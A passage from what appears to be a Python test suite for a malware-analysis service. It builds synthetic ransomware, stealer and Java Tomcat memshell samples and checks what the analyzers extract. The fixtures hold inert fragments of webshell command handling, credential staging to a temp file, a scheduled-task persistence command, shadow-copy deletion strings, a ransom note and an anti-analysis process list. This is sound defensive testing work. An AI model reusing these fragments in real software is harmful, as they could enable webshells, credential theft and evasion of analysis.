    struct.pack_into("<i", il, bge_pos + 1, loop_end - (bge_pos + 5))
    il += b"\x06\x16\x28" + struct.pack("<I", 0x0A000002)  # ldloc.0; ldc.i4.0; call ToInt32
    il += b"\x2a"                                          # ret

    mrefs = {0x0A000001: "ReadBytes", 0x0A000002: "ToInt32"}
    dec = _emulate_reactor_string_decryptor(bytes(il), enc_tbl, {}, {}, mrefs)
    assert len(dec) == 5
    vals = list(dec.values())
    assert "GetCOOKIESreg" in vals
    assert "Software\\Martin Prikryl\\WinSCP 2\\Sessions" in vals
    assert "Accounts.tdat" in vals


def test_pe_ransomware_config_exact_emails_and_wmi_shadow_format() -> None:
    """Verify pe_ransomware_config preserves exact email casing and extracts WMI shadow-copy deletion formats."""
    fake_pe = (
        b"MZ"
        + b"\x00" * 62
        + b'SCHTASKS.exe /Create /TN "Demo Update Task" /TR "C:\\demo.exe" /F\x00'
        + b"Contact: Demo.Actor2026@onionmail.org\x00\x00"
        + "Win32_ShadowCopy.ID='%s'\x00".encode("utf-16le")
    )
    rep = run_quickscan(fake_pe, "demo_rw.exe", extract_children=False)
    rc = rep["static_metadata"]["pe_ransomware_config"]
    assert rc["scheduled_tasks"][0]["task_name"] == "Demo Update Task"
    assert rc["threat_actor_emails_exact"] == ["Demo.Actor2026@onionmail.org"]
    assert rc["wmi_shadow_delete_formats"] == ["Win32_ShadowCopy.ID='%s'"]


def test_pe64_cpp_stealer_exe_cluster_and_crypto_regex() -> None:
    """Verify PE64 C++ stealer contiguous process-blocklist clustering and crypto clipper regex matching."""
    from app.services.analyzers.pe64_cpp_stealer import _CRYPTO_REGEX_RE, _extract_contiguous_exe_cluster

    events = [
        (0x140010000, "x64dbg.exe"),
        (0x140010030, "wireshark.exe"),
        (0x140010060, "fiddler.exe"),
        (0x140010090, "processhacker.exe"),
        (0x1400100C0, "cmd.exe"),
        # Distant unrelated browser target (> 256 bytes away)
        (0x140014000, "chrome.exe"),
    ]
    cluster = _extract_contiguous_exe_cluster(events, max_gap=256)
    assert cluster == ["x64dbg.exe", "wireshark.exe", "fiddler.exe", "processhacker.exe", "cmd.exe"]
    assert _CRYPTO_REGEX_RE.match("^(bc1|[13])[a-zA-HJ-NP-Z0-9]+") is not None
    assert _CRYPTO_REGEX_RE.match("^0x[a-fA-F0-9]{40}$") is not None
    assert _CRYPTO_REGEX_RE.match("^plain_text_not_crypto") is None


def test_elf32_linux_ransomware_rc4_targets_and_note() -> None:
    """Verify static ELF32 (EM_386) Linux ransomware detection: RC4, hardcoded key, targets, extension, note & emails."""
    import struct
    from app.services.analyzers.elf_ransomware import analyze_elf_ransomware

    text_va = 0x08048100
    ro_va = 0x08049000

    # Build .rodata with realistic ransomware strings
    ro_buf = bytearray()

    def add_ro(s: bytes) -> int:
        va = ro_va + len(ro_buf)
        ro_buf.extend(s + b"\x00")
        return va

    va_wild = add_ro(b"*.*")
    va_dir1 = add_ro(b"/opt")
    va_dir2 = add_ro(b"/srv/data")
    va_dir3 = add_ro(b"/home")
    va_ext = add_ro(b"%s.LOCK32")
    va_note_fmt = add_ro(b"%s/README_LOCK32.TXT")
    va_note_body = add_ro(
        b"All files encrypted! Contact support1@example-ransom.test or support2@example-ransom.test "
        b"or visit http://aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.onion"
    )
    va_key = add_ro(b"K3y!9xQm7#Lp2@Vn8$Zr4%Wb6^Td0&Yf5*Hc1(Gj")
    va_daemon = add_ro(b"sys-syncd")

    # Helper to encode x86-32 instructions: mov eax, imm32 (b8 imm32) and call rel32 (e8 rel32)
    def mov_eax(imm: int) -> bytes:
        return b"\xb8" + struct.pack("<I", imm)

    def call_rel(cur_va: int, tgt_va: int) -> bytes:
        rel = tgt_va - (cur_va + 5)
        return b"\xe8" + struct.pack("<i", rel)

    # Place stub callees first at fixed offsets in .text
    code = bytearray()
    va_memcpy = text_va + len(code)
    code.extend(b"\xc3")
    va_openlog = text_va + len(code)
    code.extend(b"\xc3")
    va_rc4 = text_va + len(code)
    code.extend(b"\xc3")
    va_find = text_va + len(code)
    code.extend(b"\xc3")
    va_sprintf = text_va + len(code)
    code.extend(b"\xc3")

    # main: references key -> memcpy, daemon -> openlog
    va_main = text_va + len(code)
    code.extend(mov_eax(va_key))
    code.extend(call_rel(text_va + len(code), va_memcpy))
    code.extend(mov_eax(va_daemon))
    code.extend(call_rel(text_va + len(code), va_openlog))
    code.extend(b"\xc3")
    sz_main = (text_va + len(code)) - va_main

    # do_heartbeat: references *.*, /opt, /srv/data, /home and calls find
    va_hb = text_va + len(code)
    for d in (va_wild, va_dir1, va_dir2, va_dir3):
        code.extend(mov_eax(d))
    code.extend(call_rel(text_va + len(code), va_find))
    code.extend(b"\xc3")
    sz_hb = (text_va + len(code)) - va_hb

    # Createkey: references %s.LOCK32 and calls _IO_sprintf
    va_ck = text_va + len(code)
    code.extend(mov_eax(va_ext))
    code.extend(call_rel(text_va + len(code), va_sprintf))
    code.extend(b"\xc3")
    sz_ck = (text_va + len(code)) - va_ck

    # EncrFile: calls _Z8_rc4FullPKvtPvm
    va_enc = text_va + len(code)
    code.extend(call_rel(text_va + len(code), va_rc4))
    code.extend(b"\xc3")
    sz_enc = (text_va + len(code)) - va_enc

    # CreateRadMe: references note body & %s/README_LOCK32.TXT
    va_note = text_va + len(code)
    code.extend(mov_eax(va_note_body))
    code.extend(mov_eax(va_note_fmt))
    code.extend(call_rel(text_va + len(code), va_sprintf))
    code.extend(b"\xc3")
    sz_note = (text_va + len(code)) - va_note

    # Build .strtab and .symtab (Elf32_Sym: st_name, st_value, st_size, st_info, st_other, st_shndx)
    strtab = bytearray(b"\x00")
    symtab = bytearray(struct.pack("<IIIBBH", 0, 0, 0, 0, 0, 0))  # STN_UNDEF

    def add_sym(name: str, va: int, sz: int) -> None:
        off = len(strtab)
        strtab.extend(name.encode("ascii") + b"\x00")
        # STB_GLOBAL (1<<4) | STT_FUNC (2) = 0x12, shndx=1 (.text)
        symtab.extend(struct.pack("<IIIBBH", off, va, sz, 0x12, 0, 1))

    add_sym("memcpy", va_memcpy, 1)
    add_sym("openlog", va_openlog, 1)
    add_sym("_Z8_rc4FullPKvtPvm", va_rc4, 1)
    add_sym("_Z4findPcPKc", va_find, 1)
    add_sym("_IO_sprintf", va_sprintf, 1)
    add_sym("main", va_main, sz_main)
    add_sym("_Z12do_heartbeatv", va_hb, sz_hb)
    add_sym("_Z9CreatekeyPcPh", va_ck, sz_ck)
    add_sym("_Z8EncrFilePc", va_enc, sz_enc)
    add_sym("_Z11CreateRadMePc", va_note, sz_note)

    # Section names (.shstrtab)
    shstrtab = bytearray(b"\x00")
    sh_names: dict[str, int] = {}
    for sn in (".text", ".rodata", ".symtab", ".strtab", ".shstrtab"):
        sh_names[sn] = len(shstrtab)
        shstrtab.extend(sn.encode("ascii") + b"\x00")

    # Assemble ELF32 file
    ehdr_size = 52
    off_text = ehdr_size
    off_ro = off_text + len(code)
    off_sym = off_ro + len(ro_buf)
    off_str = off_sym + len(symtab)
    off_shstr = off_str + len(strtab)
    off_shdr = off_shstr + len(shstrtab)

    e_ident = b"\x7fELF\x01\x01\x01" + b"\x00" * 9  # ELFCLASS32, ELFDATA2LSB, EV_CURRENT
    ehdr = struct.pack(
        "<16sHHIIIIIHHHHHH",
        e_ident,
        2,          # ET_EXEC
        3,          # EM_386
        1,          # EV_CURRENT
        va_main,    # e_entry
        0,          # e_phoff
        off_shdr,   # e_shoff
        0,          # e_flags
        ehdr_size,  # e_ehsize
        0,          # e_phentsize
        0,          # e_phnum
        40,         # e_shentsize
        6,          # e_shnum (NULL + 5 sections)
        5,          # e_shstrndx
    )

    shdrs = bytearray()
    # 0: SHT_NULL
    shdrs.extend(struct.pack("<10I", 0, 0, 0, 0, 0, 0, 0, 0, 0, 0))
    # 1: .text (SHT_PROGBITS=1, SHF_ALLOC|SHF_EXECINSTR=6)
    shdrs.extend(struct.pack("<10I", sh_names[".text"], 1, 6, text_va, off_text, len(code), 0, 0, 16, 0))
    # 2: .rodata (SHT_PROGBITS=1, SHF_ALLOC=2)
    shdrs.extend(struct.pack("<10I", sh_names[".rodata"], 1, 2, ro_va, off_ro, len(ro_buf), 0, 0, 4, 0))
    # 3: .symtab (SHT_SYMTAB=2, sh_link=4 (.strtab), sh_entsize=16)
    shdrs.extend(struct.pack("<10I", sh_names[".symtab"], 2, 0, 0, off_sym, len(symtab), 4, 1, 4, 16))
    # 4: .strtab (SHT_STRTAB=3)
    shdrs.extend(struct.pack("<10I", sh_names[".strtab"], 3, 0, 0, off_str, len(strtab), 0, 0, 1, 0))
    # 5: .shstrtab (SHT_STRTAB=3)
    shdrs.extend(struct.pack("<10I", sh_names[".shstrtab"], 3, 0, 0, off_shstr, len(shstrtab), 0, 0, 1, 0))

    elf_bytes = bytes(ehdr) + bytes(code) + bytes(ro_buf) + bytes(symtab) + bytes(strtab) + bytes(shstrtab) + bytes(shdrs)

    meta, indicators, iocs = analyze_elf_ransomware(elf_bytes, "synth_elf32_ransom")
    assert meta is not None
    assert meta["arch"] == "x86"
    assert meta["targeted_directories"] == ["/opt", "/srv/data", "/home"]
    assert meta["targeted_directory_count"] == 3
    assert meta["encrypted_extensions"] == [".LOCK32"]
    assert "RC4" in meta["symmetric_algorithms"]
    assert any(k["key_cstr"] == "K3y!9xQm7#Lp2@Vn8$Zr4%Wb6^Td0&Yf5*Hc1(Gj" for k in meta["hardcoded_symmetric_keys"])
    assert meta["ransom_note_filenames"] == ["README_LOCK32.TXT"]
    assert meta["contact_email_count"] == 2
    assert meta["daemon_names"] == ["sys-syncd"]
    assert meta["key_functions"]["target_dispatcher"]["name"] == "do_heartbeat"
    assert meta["key_functions"]["target_dispatcher"]["va"] == f"0x{va_hb:08X}"
    assert any(ind.get("mitre_technique") == "T1486" for ind in indicators)


def test_production_soc_mode_gates_ctf_solvers_by_default(monkeypatch) -> None:
    """Verify legacy CTF-specific solvers are disabled by default in production SOC mode."""
    from app.services.analyzers import ctf_solvers_enabled

    monkeypatch.delenv("KACABOX_ENABLE_CTF_SOLVERS", raising=False)
    assert ctf_solvers_enabled() is False

    monkeypatch.setenv("KACABOX_ENABLE_CTF_SOLVERS", "0")
    assert ctf_solvers_enabled() is False

    monkeypatch.setenv("KACABOX_ENABLE_CTF_SOLVERS", "1")
    assert ctf_solvers_enabled() is True


def test_java_memshell_javassist_tomcat_and_maven_forensics() -> None:
    """Verify static Java/Tomcat Javassist in-memory webshell, AES-ECB decryption, and Maven pom.xml forensics."""
    import base64
    import io
    import struct
    import zipfile
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from app.services.analyzers.java_bytecode import analyze_java_jar_or_class

    def _build_min_class(cls_name: str, methods_spec: list[tuple[str, list[str]]]) -> bytes:
        # Constant pool entries (1-based)
        cp: list[bytes] = []

        def add_utf8(s: str) -> int:
            b = s.encode("utf-8")
            cp.append(b"\x01" + struct.pack(">H", len(b)) + b)
            return len(cp)

        def add_cls(name: str) -> int:
            u = add_utf8(name)
            cp.append(b"\x07" + struct.pack(">H", u))
            return len(cp)

        def add_str(s: str) -> int:
            u = add_utf8(s)
            cp.append(b"\x08" + struct.pack(">H", u))
            return len(cp)

        this_idx = add_cls(cls_name)
        super_idx = add_cls("java/lang/Object")
        code_attr_idx = add_utf8("Code")
        void_desc_idx = add_utf8("()V")

        methods_raw = bytearray()
        for mname, ldc_strings in methods_spec:
            mname_idx = add_utf8(mname)
            bc = bytearray()
            for s in ldc_strings:
                sidx = add_str(s)
                bc.extend(b"\x13" + struct.pack(">H", sidx))  # ldc_w
            bc.append(0xB1)  # return
            code_body = struct.pack(">HHI", 2, 2, len(bc)) + bytes(bc) + struct.pack(">HH", 0, 0)
            attr = struct.pack(">HI", code_attr_idx, len(code_body)) + code_body
            methods_raw.extend(struct.pack(">HHHH", 0x0001, mname_idx, void_desc_idx, 1) + attr)

        out = bytearray()
        out.extend(struct.pack(">IHHH", 0xCAFEBABE, 0, 55, len(cp) + 1))
        for ent in cp:
            out.extend(ent)
        out.extend(struct.pack(">HHHH", 0x0021, this_idx, super_idx, 0))  # access, this, super, ifaces=0
        out.extend(struct.pack(">H", 0))  # fields=0
        out.extend(struct.pack(">H", len(methods_spec)))
        out.extend(methods_raw)
        out.extend(struct.pack(">H", 0))  # class attrs=0
        return bytes(out)

    key_str = "0123456789abcdef0123456789abcdef"
    key_dec = ", ".join(str(b) for b in key_str.encode("ascii"))
    refl_dec = ", ".join(str(b) for b in b"defineClass")
    pt_msg = b"ok_memshell_ready"
    pad_len = 16 - (len(pt_msg) % 16)
    enc = Cipher(algorithms.AES(key_str.encode("ascii")), modes.ECB()).encryptor()
    ct_b64 = base64.b64encode(enc.update(pt_msg + bytes([pad_len]) * pad_len) + enc.finalize()).decode("ascii")

    ws_code = (
        '{ String p = $1.getParameter("cmd"); String accessPwd = "deadbeefcafebabe1234567890abcdef"; '
        'HttpServletRequest req = (HttpServletRequest) $1; '
        f'SecretKeySpec secretKey = new SecretKeySpec(new byte[]{{{key_dec}}}, "AES"); '
        'Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding"); '
        f'String m = new String(new byte[]{{{refl_dec}}}); '
        f'java.lang.reflect.Method mm = null; String banner = "{ct_b64}"; }}'
    )
    cred_code = (
        '{ $_ = $proceed($$); String line = username + ":" + password; '
        f'SecretKeySpec credKey = new SecretKeySpec("{key_str}".getBytes(StandardCharsets.UTF_8), "AES"); '
        'Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding"); '
        'Files.write(Paths.get("/tmp/.staged.creds"), line.getBytes()); }'
    )

    jar_buf = io.BytesIO()
    with zipfile.ZipFile(jar_buf, "w") as zf:
        zf.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\nAgent-Class: com.demo.AgentMain\n")
        zf.writestr(
            "META-INF/maven/org.demo/Tomcat_memShell/pom.xml",
            "<project><groupId>org.demo</groupId><artifactId>Tomcat_memShell</artifactId>"
            "<name>DemoShell</name><!-- 检查版本 --></project>",
        )
        zf.writestr(
            "com/demo/AgentMain.class",
            _build_min_class(
                "com/demo/AgentMain",
                [("agentmain", ["/usr/bin/pgrep", "org.apache.catalina.startup.Bootstrap"])],
            ),
        )
        zf.writestr(
            "com/demo/ShellTransformer.class",
            _build_min_class("com/demo/ShellTransformer", [("buildShell", [ws_code])]),
        )
        zf.writestr(
            "com/demo/CredTransformer.class",
            _build_min_class("com/demo/CredTransformer", [("captureCreds", [cred_code])]),
        )

    meta, inds, _ = analyze_java_jar_or_class(jar_buf.getvalue(), "memshell.jar")
    assert meta is not None
    ms = meta["memshell_analysis"]
    assert ms is not None
    assert ms["suspicious_maven_projects"][0]["directory_name"] == "Tomcat_memShell"
    assert ms["suspicious_maven_projects"][0]["project_name"] == "DemoShell"
    assert ms["suspicious_maven_projects"][0]["non_ascii_comments"][0]["language"] == "Chinese"
    assert ms["hook_classes"][0]["class_file"] == "com/demo/AgentMain.class"
    assert ms["hook_classes"][0]["pid_discovery_programs"] == ["pgrep"]
    ws = ms["webshell_transformers"][0]
    assert ws["class_file"] == "com/demo/ShellTransformer.class"
    assert ws["method"] == "buildShell"
    assert ws["primary_trigger_parameter"] == "cmd"
    assert ws["hardcoded_passwords"] == ["deadbeefcafebabe1234567890abcdef"]
    assert ws["cipher_algorithm"] == "AES" and ws["cipher_mode"] == "ECB"
    assert ms["reflection_obfuscated_methods"][0]["decoded_ascii"] == "defineClass"
    assert ms["decrypted_responses"][0]["plaintext"] == "ok_memshell_ready"
    ct = ms["credential_transformers"][0]
    assert ct["class_file"] == "com/demo/CredTransformer.class"
    assert ct["method"] == "captureCreds"
    assert ct["secret_key_variables"] == ["credKey"]
    assert ct["staging_files"] == ["/tmp/.staged.creds"]
    mitres = {i.get("mitre_technique") for i in inds}
    assert {"T1505.003", "T1055", "T1056", "T1027"}.issubset(mitres)

























































